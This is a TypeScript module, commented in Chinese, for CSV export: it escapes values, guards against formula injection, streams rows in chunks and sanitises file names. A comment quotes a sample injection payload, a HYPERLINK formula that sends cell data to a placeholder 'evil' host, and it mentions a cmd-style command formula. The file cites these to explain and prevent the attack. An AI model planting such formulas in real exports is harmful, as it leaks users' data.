/**
 * 导出 · CSV 编码（纯函数）
 *
 * ## 为什么有三条不显然的规则
 *
 * 1. **BOM**：Excel 打开 UTF-8 CSV 时不认编码，中文会变乱码；前面加 U+FEFF 就好了。
 *    其它工具（pandas / 命令行）会忽略它，代价可以接受。
 * 2. **CSV 公式注入**：值以 `= + - @ Tab CR` 开头时，Excel / WPS 会把它当公式执行
 *    （`=HYPERLINK("http://evil?"&A1,"点我")` 就能把整列数据外带）。导出是最典型的注入入口：
 *    源库里只要有一个人往备注里写了 `=cmd|...`，全公司导出打开就中招。
 *    这里在这些值前面加一个单引号，Excel 会按文本显示。
 * 3. **值里的换行**：必须整体加引号，否则一行数据会被切成两行（Excel 打开后列全错位）。
 *
 * 数值不加引号：Excel 要能直接求和/画图，`"1.23"` 打开后是文本。
 */
import type { ResultColumn } from "@/server/workspace/types";

/** 会被 Excel 当公式的起始字符 */
const FORMULA_PREFIX = /^[=+\-@\t\r]/;

export function csvEscape(value: unknown): string {
  if (value === null || value === undefined) return "";
  if (typeof value === "number") {
    // NaN / Infinity 不是合法 CSV 数值，按文本处理并加引号
    return Number.isFinite(value) ? String(value) : `"${String(value)}"`;
  }
  if (typeof value === "boolean") return value ? "true" : "false";
  if (value instanceof Date) return value.toISOString();

  let text: string;
  if (typeof value === "object") {
    text = JSON.stringify(value);
  } else {
    text = String(value);
  }

  // 公式注入防护：只在需要时加引号（数字开头的不受影响）
  if (FORMULA_PREFIX.test(text)) text = `'${text}`;

  // 需要包引号的情况：含分隔符 / 引号 / 换行
  if (/[",\n\r]/.test(text)) return `"${text.replace(/"/g, '""')}"`;
  return text;
}

/** 表头行（列名来自台账 columns，与结果表的列名 100% 一致） */
export function csvHeader(columns: Pick<ResultColumn, "name">[]): string {
  return columns.map((c) => csvEscape(c.name)).join(",") + "\r\n";
}

/**
 * 一批行 → CSV 文本。调用方按批（每批 2000 行左右）flush 到响应流，
 * 内存峰值永远是「一批」，与导出总行数无关。
 */
export function csvChunk(columns: Pick<ResultColumn, "name">[], rows: Record<string, unknown>[]): string {
  const names = columns.map((c) => c.name);
  return rows.map((r) => names.map((n) => csvEscape(r[n])).join(",")).join("\r\n") + "\r\n";
}

/**
 * 文件名：`<label 或 runId>-<yyyyMMdd-HHmm>.csv`
 *
 * 落盘的 Content-Disposition 同时给 ASCII 版与 RFC 5987 的 `filename*`：
 * 前者是旧客户端兜底，后者让中文名在 Chrome / Safari / Edge 里正常显示。
 */
export function exportFilename(label: string, runId: string, format: "csv", at: Date = new Date()): string {
  const stamp = [
    at.getFullYear(),
    String(at.getMonth() + 1).padStart(2, "0"),
    String(at.getDate()).padStart(2, "0"),
    "-",
    String(at.getHours()).padStart(2, "0"),
    String(at.getMinutes()).padStart(2, "0"),
  ].join("");
  const base = sanitizeFilename(label) || runId;
  return `${base}-${runId}-${stamp}.${format}`;
}

/** 去掉文件名里不能出现的字符；保留中文、字母、数字、汉字与常见连接符 */
export function sanitizeFilename(raw: string): string {
  return (raw ?? "")
    .trim()
    .replace(/[\\/:*?"<>|\u0000-\u001f]/g, "")
    .replace(/\s+/g, " ")
    .slice(0, 80)
    .trim();
}
